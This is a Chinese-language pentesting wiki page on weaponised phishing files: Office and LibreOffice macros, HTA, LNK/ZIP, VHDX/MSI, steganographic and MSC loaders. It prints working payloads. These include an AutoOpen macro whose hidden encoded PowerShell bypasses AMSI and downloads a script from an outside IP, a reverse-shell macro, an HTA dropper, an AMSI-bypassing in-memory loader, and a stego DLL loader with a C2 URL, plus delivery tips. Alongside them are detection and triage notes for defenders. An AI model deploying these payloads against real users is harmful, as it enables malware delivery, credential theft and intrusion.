# <span class="translation-source-anchor" id="phishing-files--documents"></span>钓鱼文件与文档

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="office-documents"></span>Office 文档

Microsoft Word 在打开文件前会执行文件数据验证。验证的形式是依据 OfficeOpenXML 标准识别数据结构。如果在识别数据结构时发生任何错误，将不会打开正在分析的文件。

通常，包含宏的 Word 文件使用 `.docm` 扩展名。不过，也可以通过更改文件扩展名来重命名文件，同时保留其执行宏的能力。\
例如，RTF 文件按设计不支持宏，但将 DOCM 文件重命名为 RTF 后，Microsoft Word 仍会处理该文件，并且该文件仍能够执行宏。\
相同的内部结构和机制适用于 Microsoft Office 套件中的所有软件（Excel、PowerPoint 等）。

可以使用以下命令检查某些 Office 程序将执行哪些扩展名：

```bash
assoc | findstr /i "word excel powerp"
```

引用了包含宏的远程模板的 DOCX 文件（文件 –选项 –加载项 –管理：模板 –转到）也可以“执行”宏。

### <span class="translation-source-anchor" id="external-image-load"></span>加载外部图像

转到：_插入 --> 快速部件 --> 域_\
_**类别**：链接和引用，**域名**：includePicture，以及 **文件名或 URL**：_ http://<ip>/whatever

![Office 文档 - 加载外部图像：转到：插入 -- 快速部件 -- 域](<../../images/image (155).png>)

若要分析收到的文档，而不是创建文档，请参阅 [VBA 宏分析：垃圾代码和 UserForm](../basic-forensic-methodology/specific-software-file-type-tricks/office-file-analysis.md#vba-macro-analysis-junk-code-and-userforms)。

### <span class="translation-source-anchor" id="macros-backdoor"></span>宏后门

可以使用宏从文档中运行任意代码。

#### <span class="translation-source-anchor" id="autoload-functions"></span>自动加载函数

它们越常见，越有可能被 AV 检测到。

- AutoOpen()
- Document_Open()

#### <span class="translation-source-anchor" id="macros-code-examples"></span>宏代码示例

```vba
Sub AutoOpen()
    CreateObject("WScript.Shell").Exec ("powershell.exe -nop -Windowstyle hidden -ep bypass -enc JABhACAAPQAgACcAUwB5AHMAdABlAG0ALgBNAGEAbgBhAGcAZQBtAGUAbgB0AC4AQQB1AHQAbwBtAGEAdABpAG8AbgAuAEEAJwA7ACQAYgAgAD0AIAAnAG0AcwAnADsAJAB1ACAAPQAgACcAVQB0AGkAbABzACcACgAkAGEAcwBzAGUAbQBiAGwAeQAgAD0AIABbAFIAZQBmAF0ALgBBAHMAcwBlAG0AYgBsAHkALgBHAGUAdABUAHkAcABlACgAKAAnAHsAMAB9AHsAMQB9AGkAewAyAH0AJwAgAC0AZgAgACQAYQAsACQAYgAsACQAdQApACkAOwAKACQAZgBpAGUAbABkACAAPQAgACQAYQBzAHMAZQBtAGIAbAB5AC4ARwBlAHQARgBpAGUAbABkACgAKAAnAGEAewAwAH0AaQBJAG4AaQB0AEYAYQBpAGwAZQBkACcAIAAtAGYAIAAkAGIAKQAsACcATgBvAG4AUAB1AGIAbABpAGMALABTAHQAYQB0AGkAYwAnACkAOwAKACQAZgBpAGUAbABkAC4AUwBlAHQAVgBhAGwAdQBlACgAJABuAHUAbABsACwAJAB0AHIAdQBlACkAOwAKAEkARQBYACgATgBlAHcALQBPAGIAagBlAGMAdAAgAE4AZQB0AC4AVwBlAGIAQwBsAGkAZQBuAHQAKQAuAGQAbwB3AG4AbABvAGEAZABTAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwAxADkAMgAuADEANgA4AC4AMQAwAC4AMQAxAC8AaQBwAHMALgBwAHMAMQAnACkACgA=")
End Sub
```

```vba
Sub AutoOpen()

  Dim Shell As Object
  Set Shell = CreateObject("wscript.shell")
  Shell.Run "calc"

End Sub
```

```vba
Dim author As String
author = oWB.BuiltinDocumentProperties("Author")
With objWshell1.Exec("powershell.exe -nop -Windowsstyle hidden -Command-")
 .StdIn.WriteLine author
 .StdIn.WriteBlackLines 1
```

```vba
Dim proc As Object
Set proc = GetObject("winmgmts:\\.\root\cimv2:Win32_Process")
proc.Create "powershell <beacon line generated>
```

#### <span class="translation-source-anchor" id="excel-workbook_open-with-payload-fragments-in-cells"></span>在 Excel 的 `Workbook_Open` 中使用单元格存放负载片段

`.xlsm` 宏可以将编码后的可执行文件存放在工作表单元格中，而不是 VBA 源代码里。在报告的示例中，`Workbook_Open` 会调用一个例程，从 `Sheets("Sheet 1").Range("D11")` 开始向下拼接单元格中的 Base64 内容，直到遇到空单元格，然后对其解码，将其写入 `%ProgramData%` 下，并启动它。必须启用宏或允许其自动运行；摘录仅展示了单元格重组过程，没有展示解码和写入文件的辅助函数。<sup>[[17]](#references)[[18]](#references)</sup>

```vba
Set payload_range = Sheets("Sheet 1").Range("D11")
Do While payload_range.Value <> ""
    base64_payload = base64_payload & payload_range.Value
    Set payload_range = payload_range.Offset(1, 0)
Loop
```

报告中的例程仅在 `Dir(payload) = ""` 时写入并启动文件。如果该路径已存在，则后续打开时会跳过这两个操作。<sup>[[17]](#references)</sup>

#### <span class="translation-source-anchor" id="manually-remove-metadata"></span>手动删除元数据

转到 **文件 > 信息 > 检查文档 > 检查文档**，打开“文档检查器”。点击 **检查**，然后点击 **文档属性和个人信息**旁边的 **全部删除**。

#### <span class="translation-source-anchor" id="doc-extension"></span>Doc 扩展名

完成后，选择**另存为类型**下拉菜单，将格式从 **`.docx`** 更改为 **Word 97-2003 `.doc`**。\
这样做是因为 **`.docx`文件中无法保存宏**，而且启用宏的 **`.docm`** 扩展名也带有**污名** ****（例如， 缩略图标上有一个巨大的`!`，某些网络/电子邮件网关还会完全拦截这类文件）。因此，**这个旧版`.doc`扩展名是最佳折衷方案**。

#### <span class="translation-source-anchor" id="malicious-macros-generators"></span>恶意宏生成器

- macOS
  - [**macphish**](https://github.com/cldrn/macphish)
  - [**Mythic 宏生成器**](https://github.com/cedowens/Mythic-Macro-Generator)

## <span class="translation-source-anchor" id="libreoffice-odt-auto-run-macros-basic"></span>LibreOffice ODT 自动运行宏（Basic）

LibreOffice Writer 文档可以嵌入 Basic 宏，并将宏绑定到**打开文档**事件，以便在文件打开时自动执行（工具 → 自定义 → 事件 → 打开文档 → 宏…）。<sup>[[1]](#references)</sup>一个简单的反向 Shell 宏如下：

```vb
Sub Shell
    Shell("cmd /c powershell -enc BASE64_PAYLOAD"""")
End Sub
```

注意字符串中的双引号（`""`）——LibreOffice Basic 使用它们来转义字面引号，因此以`...==""")`结尾的负载可以确保内部命令和 Shell 参数的引号都正确闭合。

投递提示：

- 另存为`.odt`，并将宏绑定到文档事件，使其在打开文件时立即运行。
- 使用`swaks`发送电子邮件时，请使用`--attach @resume.odt`（必须带上`@`，这样发送的才是文件字节，而不是作为附件发送的文件名字符串）。在滥用接受任意`RCPT TO`收件人而不进行验证的 SMTP 服务器时，这一点至关重要。

## <span class="translation-source-anchor" id="hta-files"></span>HTA 文件

HTA 是一种 Windows 程序，**结合了 HTML 和脚本语言（例如 VBScript 和 JScript）**。它会生成用户界面，并作为“完全受信任”的应用程序运行，不受浏览器安全模型的约束。

HTA 使用 **`mshta.exe`** 执行，该程序通常会随**Internet Explorer**一同**安装**，因此 **`mshta`依赖 IE**。因此，如果 IE 已被卸载，HTA 将无法执行。

```html
<--! Basic HTA Execution -->
<html>
  <head>
    <title>Hello World</title>
  </head>
  <body>
    <h2>Hello World</h2>
    <p>This is an HTA...</p>
  </body>

  <script language="VBScript">
    Function Pwn()
      Set shell = CreateObject("wscript.Shell")
      shell.run "calc"
    End Function

    Pwn
  </script>
</html>
```

```html
<--! Cobal Strike generated HTA without shellcode -->
<script language="VBScript">
  Function var_func()
  	var_shellcode = "<shellcode>"

  	Dim var_obj
  	Set var_obj = CreateObject("Scripting.FileSystemObject")
  	Dim var_stream
  	Dim var_tempdir
  	Dim var_tempexe
  	Dim var_basedir
  	Set var_tempdir = var_obj.GetSpecialFolder(2)
  	var_basedir = var_tempdir & "\" & var_obj.GetTempName()
  	var_obj.CreateFolder(var_basedir)
  	var_tempexe = var_basedir & "\" & "evil.exe"
  	Set var_stream = var_obj.CreateTextFile(var_tempexe, true , false)
  	For i = 1 to Len(var_shellcode) Step 2
  	    var_stream.Write Chr(CLng("&H" & Mid(var_shellcode,i,2)))
  	Next
  	var_stream.Close
  	Dim var_shell
  	Set var_shell = CreateObject("Wscript.Shell")
  	var_shell.run var_tempexe, 0, true
  	var_obj.DeleteFile(var_tempexe)
  	var_obj.DeleteFolder(var_basedir)
  End Function

  var_func
  self.close
</script>
```

## <span class="translation-source-anchor" id="fake-attachment-cards-in-html-email"></span>HTML 邮件中的伪造附件卡片

HTML 邮件可以仿照服务提供商原生的附件预览卡片，而不实际携带附件。Talos 发现，有人使用四个经过 Base64 编码的内嵌 PNG MIME 部分重建了 Gmail 卡片。完整的视觉控件被包裹在一个锚点中，并通过`?m=<target-id>`中的收件人值实现对每位收件人的跟踪。链接以`//`开头，而不是`http://`或`https://`；浏览器会解析这种协议相对形式，但只匹配完整 URL 的 URL 提取器可能会漏掉它。<sup>[[11]](#references)</sup>

分析时，应检查原始 MIME，而不是相信渲染后的附件列表。还原内嵌图像部分如何构成视觉卡片，识别包裹它的锚点，并在提取 URL 前规范化协议相对形式的`href`值。<sup>[[11]](#references)</sup>

有关信封/标头发件人伪造和 DMARC 对齐测试，请参阅[SMTP 邮件伪造应对措施](../../network-services-pentesting/pentesting-smtp/index.html#spf-pass-with-an-unaligned-visible-sender)。

## <span class="translation-source-anchor" id="forcing-ntlm-authentication"></span>强制进行 NTLM 身份验证

有几种方法可以**远程强制进行 NTLM 身份验证**，例如，可以在用户会访问的电子邮件或 HTML 中添加**不可见图像**（甚至可以通过 HTTP 中间人攻击？）。或者向受害者发送**文件地址**，使其只需**打开文件夹**就会**触发** **身份验证。**

**请在以下页面中查看这些思路及更多内容：**


{{#ref}}
../../windows-hardening/active-directory-methodology/printers-spooler-service-abuse.md
{{#endref}}


{{#ref}}
../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### <span class="translation-source-anchor" id="ntlm-relay"></span>NTLM 中继

请别忘了，你不仅可以窃取哈希或身份验证信息，还可以**实施 NTLM 中继攻击**：

- [**NTLM 中继攻击**](../pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#ntlm-relay-attack)
- [**AD CS ESC8（NTLM 中继到证书）**](../../windows-hardening/active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8)

## <span class="translation-source-anchor" id="lnk-to-ftpexe-local-command-staging"></span>指向 `ftp.exe` 的 LNK 本地命令暂存

快捷方式可以启动 `ftp.exe -s:icon.ico`，并使用扩展名伪装成图像的文本命令文件。<sup>[[12]](#references)</sup> `-s:` 选项会读取本地 FTP 命令；在 Windows 8 及更高版本中， 该文件必须采用 UTF-8 编码。<sup>[[13]](#references)</sup>以 `!` 开头的行会通过 `cmd /c` 运行本地命令，而不会将该命令发送到 FTP 服务器。这条本地执行路径不需要建立 FTP 连接。<sup>[[14]](#references)</sup>在报告的攻击链中，FTP 脚本又调用了第二个命令文件。完整的 `!` 行很重要：单独使用 `!more res.ico` 只会显示文件，而通过管道传递给 `cmd` 则会执行其内容。<sup>[[12]](#references)[[14]](#references)</sup>

同一攻击链使用了一个定期任务，反复读取可写的命令文件，而不是每次更新都安装新的可执行文件。任务操作为 `conhost --headless cmd /c more C:\Users\Public\Music\err.log|cmd`；文件中包含一条命令，运行时会获取指令。一种相关变体会在计划任务运行前下载替换用的命令文件。任务触发时，该文件必须存在且可读；`conhost` 不会将任务提升到超出其配置用户令牌的权限。<sup>[[12]](#references)</sup>有关任务机制，请参阅[计划任务执行](../../windows-hardening/lateral-movement/atexec.md)。

## <span class="translation-source-anchor" id="vhdx-shortcut-with-hidden-msi-and-decoy-document"></span>带隐藏 MSI 和诱饵文档的 VHDX 快捷方式

挂载的 VHDX 可以显示一个可见的 LNK，同时将 MSI 和诱饵电子表格隐藏在同一卷中。在报告的攻击链中，LNK 使用了 `cmd.exe /c Visa_Details.msi & Attachment-2.xls`。分隔符 `&` 会打开诱饵文件，即使安装程序命令失败也不例外；文档打开并不能证明安装成功。这是[MSI 自定义操作执行](../../windows-hardening/windows-local-privilege-escalation/create-msi-with-wix.md)的一种投递变体，本身并不是 MSI 权限提升。<sup>[[12]](#references)</sup>

对于此 MSI，`CustomAction.Type` **194** 将存储在 `Binary` 表中的 EXE（**2**）与忽略返回代码（**64**）和异步（**128**）标志组合在一起。**64 + 128** 组合表示 Windows Installer 不会等待 EXE 执行完毕；单独使用 128 标志则会在序列结束时等待。<sup>[[15]](#references)[[16]](#references)</sup>在将执行归因于该嵌入式 EXE 之前，请检查操作的 `Source` 与 `Binary` 表是否对应，并确认其在 `InstallExecuteSequence` 中的位置 ，以判断是否应将执行归因于该嵌入式 EXE。<sup>[[12]](#references)[[15]](#references)</sup>[WebDAV UNC 路径可以传送远程 MSI](../../network-services-pentesting/pentesting-web/put-method-webdav.md#remote-msi-from-a-webdav-unc-path)，但这是不同的入口点。

## <span class="translation-source-anchor" id="lnk-loaders--zip-embedded-payloads-fileless-chain"></span>LNK 加载器 + ZIP 嵌入式载荷（无文件链）

效果显著的攻击活动会投递一个 ZIP 文件，其中包含两个合法的诱饵文档（PDF/DOCX）和一个恶意 .lnk。诀窍在于，真正的 PowerShell 加载器存储在 ZIP 的原始字节中、位于一个唯一标记之后；而 .lnk 会提取并完全在内存中运行它。<sup>[[2]](#references)</sup>

.lnk PowerShell 单行命令的典型执行流程：

1) 在常见路径中查找原始 ZIP：桌面、下载、文档、%TEMP%、%ProgramData% 以及当前工作目录的父目录。
2) 读取 ZIP 字节并查找硬编码标记（例如 xFIQCV）。标记之后的所有内容都是嵌入式 PowerShell 载荷。
3) 将 ZIP 复制到 %ProgramData%，在该目录中解压，并打开诱饵 .docx 以显得像合法文件。
4) 绕过当前进程的 AMSI：`[System.Management.Automation.AmsiUtils]::amsiInitFailed = $true`
5) 对下一阶段进行反混淆（例如移除所有 # 字符），并在内存中执行。

用于提取并运行嵌入式阶段的 PowerShell 示例框架：

```powershell
$marker   = [Text.Encoding]::ASCII.GetBytes('xFIQCV')
$paths    = @(
  "$env:USERPROFILE\Desktop", "$env:USERPROFILE\Downloads", "$env:USERPROFILE\Documents",
  "$env:TEMP", "$env:ProgramData", (Get-Location).Path, (Get-Item '..').FullName
)
$zip = Get-ChildItem -Path $paths -Filter *.zip -ErrorAction SilentlyContinue -Recurse | Sort-Object LastWriteTime -Descending | Select-Object -First 1
if(-not $zip){ return }
$bytes = [IO.File]::ReadAllBytes($zip.FullName)
$idx   = [System.MemoryExtensions]::IndexOf($bytes, $marker)
if($idx -lt 0){ return }
$stage = $bytes[($idx + $marker.Length) .. ($bytes.Length-1)]
$code  = [Text.Encoding]::UTF8.GetString($stage) -replace '#',''
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
Invoke-Expression $code
```

备注
- 投递过程常滥用信誉良好的 PaaS 子域名（例如 *.herokuapp.com），并可能对载荷设置访问条件（根据 IP/UA 提供无害 ZIP 文件）。
- 下一阶段通常会解密 base64/XOR shellcode，并通过 Reflection.Emit + VirtualAlloc 执行，以尽量减少磁盘痕迹。

同一攻击链中使用的持久化方式
- 劫持 Microsoft Web Browser 控件的 COM TypeLib，使 IE/Explorer 或任何嵌入该控件的应用自动重新启动载荷。<sup>[[2]](#references)[[4]](#references)</sup>详情和可直接使用的命令见此处：

{{#ref}}
../../windows-hardening/windows-local-privilege-escalation/com-hijacking.md
{{#endref}}

Hunting/IOCs
- 包含 ASCII 标记字符串（例如 xFIQCV）的 ZIP 文件；该字符串附加在归档数据之后。
- 会枚举父目录/用户文件夹以定位 ZIP 并打开诱饵文档的 .lnk。
- 通过 `[System.Management.Automation.AmsiUtils]::amsiInitFailed` 篡改 AMSI。
- 持续时间较长的业务往来邮件线程，最终以托管在可信 PaaS 域名下的链接收尾。

## <span class="translation-source-anchor" id="lnk-decoy-first-staging--scheduled-task-persistence--trusted-cpl-side-loading"></span>LNK 先展示诱饵 → 通过计划任务实现持久化 → 可信 CPL 侧载

另一个反复出现的模式是**伪装成文档的 `.lnk`**，它会立即打开无害的诱饵，同时在后台部署真正的攻击链。<sup>[[3]](#references)</sup>

观察到的工作流程：
1. 快捷方式**伪装成 PDF**，并使用 `conhost.exe` 或类似代理来启动经过混淆的 PowerShell 下载器。
2. PowerShell 会拆分明显的标记（`iw''r`、`g''c''i`、`r''e''n`、`c''p''i`、`&(g''cm sch*)`），使得查找 `iwr`、`gci`、`ren`、`cpi` 或 `schtasks` 的简单检测无法发现该命令。
3. 该加载器会**先下载诱饵文档**并为受害者打开它，然后在后台重建恶意文件。
4. 载荷可能使用**伪装扩展名**编写，随后通过剥离填充字符来重命名，从而延迟明显的`.exe` / `.cpl`文件出现。
5. 攻击者通过**按分钟触发的计划任务**建立持久化，该任务从用户可写路径启动受信任的主机二进制文件。

此模式的简要狩猎线索：

```powershell
# Suspicious split-token PowerShell seen in LNK chains
iw''r
r''e''n
&(g''cm sch*) /create /Sc minute /tn GoogleErrorReport /tr "$env:PUBLIC\Fondue"
```

值得留意的一种暂存目录布局是：
- `C:\Users\Public\<decoy>.pdf`
- `C:\Users\Public\<trusted>.exe`
- `C:\Users\Public\<malicious>.cpl` 或 `.dll`
- `C:\Windows\Tasks\<blob>.dat`

### <span class="translation-source-anchor" id="why-the-second-stage-is-stealthy"></span>第二阶段为何具有隐蔽性

在 Rapid7 的案例研究中，计划任务反复从`C:\Users\Public\`启动 **`Fondue.exe`**。由于 **`APPWIZ.cpl`** 被放置在其旁边，并导出了 **`RunFODW`**，受信任的 Microsoft 二进制文件侧载了攻击者的 CPL，而不是合法的系统副本。

随后，CPL 会：
- 从`C:\Windows\Tasks\editor.dat`读取一个**AES-256-CBC**数据块
- 通过**Windows CNG / `bcrypt.dll`** 对其解密
- 分配可执行内存并复制解密后的 shellcode
- 将 shellcode 指针作为 **`EnumUILanguagesW`** 的回调函数，间接执行它

最后这一步值得单独狩猎：恶意软件通常会避免直接跳转`((void(*)())buf)()`，转而滥用**接受回调的合法 WinAPI**来转移执行流。

这次行动中解密出的载荷是**Donut** shellcode，它随后在内存中完整映射最终 PE，并在当前进程中修补**AMSI/WLDP/ETW**，然后移交执行。有关侧载和驻留内存的后处理的深入说明，请参阅：

{{#ref}}
../../windows-hardening/windows-local-privilege-escalation/dll-hijacking/README.md
{{#endref}}

{{#ref}}
../../windows-hardening/av-bypass.md
{{#endref}}

实用的狩猎切入点：
- `.lnk`启动`powershell.exe`或`conhost.exe`，随后出现可见的诱饵文档。
- 短暂下载到 **`C:\Users\Public\`**，随后立即将荒诞扩展名重命名。
- 名称平淡（如`GoogleErrorReport`）且从**用户可写目录**执行的计划任务。
- 受信任的二进制文件从同一非系统目录加载 **`.cpl` / `.dll`** 文件。
- 写入 **`C:\Windows\Tasks\`** 目录下、随后由侧载模块读取的 Base64 文本数据块。

有关通过 WebDAV 直接远程加载小程序（而非从本地侧载 CPL），请参阅[通过 WebDAV 访问控制面板小程序](../../network-services-pentesting/pentesting-web/put-method-webdav.md#remote-control-panel-applets-over-webdav)。

## <span class="translation-source-anchor" id="steganography-delimited-payloads-in-images-powershell-stager"></span>图像中以隐写术分隔符标记的载荷（PowerShell 暂存器）

近期的加载器链会投递经过混淆的 JavaScript/VBS，用于解码并运行 Base64 PowerShell 暂存器。该暂存器会下载一张图像（通常是 GIF），其中包含以纯文本形式隐藏在唯一首尾标记之间的 Base64 编码 .NET DLL。脚本会搜索这些分隔符（实际案例中见过的示例：«<<sudo_png>> … <<sudo_odt>>>»），提取中间文本，将其进行 Base64 解码为字节，在内存中加载程序集，并使用 C2 URL 调用已知的入口方法。<sup>[[5]](#references)</sup>

工作流程
- 阶段 1：归档的 JS/VBS 投放器 → 解码嵌入的 Base64 → 使用 -nop -w hidden -ep bypass 启动 PowerShell 暂存器。
- 阶段 2：PowerShell 暂存器 → 下载图像，提取由标记分隔的 Base64，在内存中加载 .NET DLL 并调用其方法（例如 VAI），传入 C2 URL 和选项。
- 阶段 3：加载器获取最终载荷，通常通过进程空洞化将其注入可信二进制文件（常见的是 MSBuild.exe）。<sup>[[7]](#references)[[8]](#references)</sup> 在此了解有关进程空洞化和可信实用程序代理执行的更多信息：

{{#ref}}
../../reversing/common-api-used-in-malware.md
{{#endref}}

从图像中提取 DLL 并在内存中调用 .NET 方法的 PowerShell 示例：

<details>
<summary>PowerShell 隐写载荷提取器和加载器</summary>

```powershell
# Download the carrier image and extract a Base64 DLL between custom markers, then load and invoke it in-memory
param(
  [string]$Url    = 'https://example.com/payload.gif',
  [string]$StartM = '<<sudo_png>>',
  [string]$EndM   = '<<sudo_odt>>',
  [string]$EntryType = 'Loader',
  [string]$EntryMeth = 'VAI',
  [string]$C2    = 'https://c2.example/payload'
)
$img = (New-Object Net.WebClient).DownloadString($Url)
$start = $img.IndexOf($StartM)
$end   = $img.IndexOf($EndM)
if($start -lt 0 -or $end -lt 0 -or $end -le $start){ throw 'markers not found' }
$b64 = $img.Substring($start + $StartM.Length, $end - ($start + $StartM.Length))
$bytes = [Convert]::FromBase64String($b64)
$asm = [Reflection.Assembly]::Load($bytes)
$type = $asm.GetType($EntryType)
$method = $type.GetMethod($EntryMeth, [Reflection.BindingFlags] 'Public,Static,NonPublic')
$null = $method.Invoke($null, @($C2, $env:PROCESSOR_ARCHITECTURE))
```

</details>

备注
- 这是 ATT&CK T1027.003（隐写术/标记隐藏）。<sup>[[6]](#references)</sup>标记因攻击活动而异。
- 在加载程序集之前，通常会绕过 AMSI/ETW 并对字符串进行去混淆。
- 狩猎：扫描已下载的图像以查找已知分隔符；识别访问图像并立即解码 Base64 数据块的 PowerShell 活动。

另请参阅隐写工具和提取技术：

{{#ref}}
../../stego/workflow/README.md#quick-triage-checklist
{{#endref}}

## <span class="translation-source-anchor" id="jsvbs-droppers--base64-powershell-staging"></span>JS/VBS 投放器 → Base64 PowerShell 暂存

一种反复出现的初始阶段，是通过归档文件投递一个小型、高度混淆的 `.js` 或 `.vbs` 文件。它唯一的用途是解码嵌入的 Base64 字符串，并使用 `-nop -w hidden -ep bypass` 启动 PowerShell，以通过 HTTPS 引导下一阶段。<sup>[[5]](#references)</sup>

基本逻辑（抽象）：
- 读取自身文件内容
- 在无关字符串之间定位 Base64 数据块
- 解码为 ASCII PowerShell 脚本
- 使用 `wscript.exe`/`cscript.exe` 调用 `powershell.exe` 执行

狩猎线索
- 归档的 JS/VBS 附件启动 `powershell.exe`，且命令行中包含 `-enc`/`FromBase64String`。
- `wscript.exe` 从用户临时目录路径启动 `powershell.exe -nop -w hidden`。

## <span class="translation-source-anchor" id="msc-documents-as-execution-containers-grimresource"></span>作为执行容器的 MSC 文档（GrimResource）

Microsoft 管理控制台文件（`.msc`）是通常由 `mmc.exe` 打开的 XML 控制台定义。**GrimResource** 利用对包含旧式 XSS 原语的 `apds.dll` 资源的 `StringTable` 引用， 因此，用户打开精心构造的控制台时，会导致 JavaScript 在 `mmc.exe` 内运行。观察到的样本将基于 `transformNode` 的混淆与 **DotNetToJScript** 结合，无需使用常见的 Office 宏路径即可实例化 .NET 载荷。<sup>[[9]](#references)</sup>

进行静态初筛时，应将不受信任的 MSC 文件视为文本处理，**不要**双击打开：<sup>[[9]](#references)</sup>

```bash
file lure.msc
xmllint --format lure.msc > lure.formatted.xml
grep -Eina 'apds\.dll|res://|StringTable|transformNode|ActiveXObject|FromBase64String' lure.formatted.xml
strings -el lure.msc | grep -Ei 'powershell|cmd\.exe|http|base64'
```

高信号价值的运行时调查线索包括：`mmc.exe` 加载 CLR 或脚本组件、建立网络连接，或启动 `powershell.exe`、`cmd.exe`、`wscript.exe`、`cscript.exe`、`mshta.exe`、`rundll32.exe` 或其他异常可执行文件。这种格式本身是合法的，因此检测应关联**来源 + 可疑的 XML/脚本内容 + `mmc.exe` 行为**，而不是封锁所有 MSC 文件。<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="pdfqr-redirectors-and-payload-gating"></span>PDF/二维码重定向与载荷门控

PDF 无需利用漏洞也能发挥作用。近期攻击活动会在看似无害的文档中放入**二维码或普通链接**，让浏览器会话脱离邮件防护，并根据收件人地址个性化目标页面。Microsoft 记录了 2025 年的 PDF 攻击活动：其中的二维码 URL 针对每位收件人各不相同，并指向用于窃取凭据的 RaccoonO365 基础设施；另一条攻击链则利用 IP/环境门控，向选定访客返回 JavaScript/MSI 路径，而向扫描器或不符合条件的客户端返回无害 PDF。<sup>[[10]](#references)</sup>

对 PDF 的行为和渲染出的二维码都进行初筛。二维码可能是矢量绘制的，而非以可提取图像的形式存储，因此除了提取嵌入图像，也要将每一页栅格化：

```bash
pdfid.py lure.pdf
pdfdetach -list lure.pdf
qpdf --qdf --object-streams=disable lure.pdf expanded.pdf
grep -aE '/(URI|OpenAction|AA|Launch|EmbeddedFile)|https?://' expanded.pdf
pdfimages -png lure.pdf image
pdftoppm -png -r 300 lure.pdf page
zbarimg --quiet image-*.png page-*.png
```

在隔离的分析系统中检查解码后的目标地址和重定向过程，不要进行身份验证。有用的狩猎特征包括：邮件正文几乎为空、仅含二维码的 PDF；嵌入查询参数中的收件人邮箱；经过多个信誉良好的托管服务的重定向；以及根据 IP、地理位置、Cookie、引荐来源或用户代理返回不同内容。使用受控配置文件对比请求，因为单次沙箱抓取可能只会收到诱饵内容。<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="windows-files-to-steal-ntlm-hashes"></span>用于窃取 NTLM 哈希的 Windows 文件

查看有关**窃取 NTLM 凭据的途径**的页面：

{{#ref}}
../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md
{{#endref}}




## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [HTB Job – LibreOffice 宏 → IIS WebShell → GodPotato](https://0xdf.gitlab.io/2026/01/26/htb-job.html)
- [2] [Check Point Research – ZipLine Campaign：针对美国公司的复杂网络钓鱼攻击](https://research.checkpoint.com/2025/zipline-phishing-campaign/)
- [3] [Rapid7 – Malware à la Mode：追踪 Dropping Elephant 通过中国主题加载器链实施的攻击手法](https://www.rapid7.com/blog/post/tr-malware-tracking-dropping-elephant-tradecraft-china-themed-loader-chain)
- [4] [劫持 TypeLib – 新型 COM 持久化技术（CICADA8）](https://cicada-8.medium.com/hijack-the-typelib-new-com-persistence-technique-32ae1d284661)
- [5] [Unit 42 – PhantomVAI 加载器分发多种信息窃取程序](https://unit42.paloaltonetworks.com/phantomvai-loader-delivers-infostealers/)
- [6] [MITRE ATT&CK – 隐写术（T1027.003）](https://attack.mitre.org/techniques/T1027/003/)
- [7] [MITRE ATT&CK – 进程空洞化（T1055.012）](https://attack.mitre.org/techniques/T1055/012/)
- [8] [MITRE ATT&CK – 可信开发者实用程序代理执行：MSBuild（T1127.001）](https://attack.mitre.org/techniques/T1127/001/)
- [9] [Elastic Security Labs – GrimResource：利用 Microsoft 管理控制台进行初始访问和规避](https://www.elastic.co/security-labs/threat-command/grimresource)
- [10] [Microsoft Security Blog – 威胁行为者利用报税季发起以税务为主题的网络钓鱼活动](https://www.microsoft.com/en-us/security/blog/2025/04/03/threat-actors-leverage-tax-season-to-deploy-tax-themed-phishing-campaigns/)
- [11] [Cisco Talos – UAT-11587 投递链与 Antino 后门](https://blog.talosintelligence.com/china-nexus-uat-11587-targets-government-and-policy-organizations-across-asia-with-antino-backdoor/)
- [12] [FortiGuard Labs - BITTER 借助 PapRAT 扩充其武器库](https://www.fortinet.com/blog/threat-research/bitter-expands-its-arsenal-with-paprat)
- [13] [Microsoft Learn - ftp 命令](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/ftp)
- [14] [LOLBAS - Ftp.exe](https://lolbas-project.github.io/lolbas/Binaries/Ftp/)
- [15] [Microsoft Learn - 自定义操作类型 2](https://learn.microsoft.com/en-us/windows/win32/msi/custom-action-type-2)
- [16] [Microsoft Learn - 自定义操作返回处理选项](https://learn.microsoft.com/en-us/windows/win32/msi/custom-action-return-processing-options)
- [17] [Virus Bulletin - Gorbag：边境上的兽人（白皮书）](https://virusbulletin.com/uploads/pdf/conference/vb2026/papers/Gorbag-Orcs-at-the-border.pdf)
- [18] [ESET Research - Gorbag：边境上的兽人从乌克兰收集情报](https://welivesecurity.com/en/eset-research/gorbag-orcs-border-harvesting-intelligence-ukraine)

{{#include ../../banners/hacktricks-training.md}}
